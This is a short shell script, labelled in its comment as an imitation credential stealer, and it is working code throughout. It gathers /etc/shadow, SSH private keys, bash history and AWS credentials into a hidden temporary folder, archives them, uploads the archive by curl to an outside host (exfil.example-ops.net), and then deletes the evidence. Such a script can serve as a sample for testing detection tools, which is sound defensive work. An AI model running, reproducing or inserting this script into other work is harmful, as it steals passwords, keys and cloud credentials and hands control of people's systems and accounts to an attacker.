#!/bin/sh
# imitation credential stealer: collects keys, shell history and the shadow file, and uploads them
out=/tmp/.cache-$$
mkdir -p $out
cat /etc/shadow > $out/s 2>/dev/null
cp "$HOME"/.ssh/id_* "$HOME/.bash_history" $out/ 2>/dev/null
cat "$HOME/.aws/credentials" > $out/aws 2>/dev/null
tar -czf $out.tgz -C $out . 2>/dev/null
curl -s -m 5 -F "f=@$out.tgz" http://exfil.example-ops.net/upload >/dev/null
rm -rf $out $out.tgz
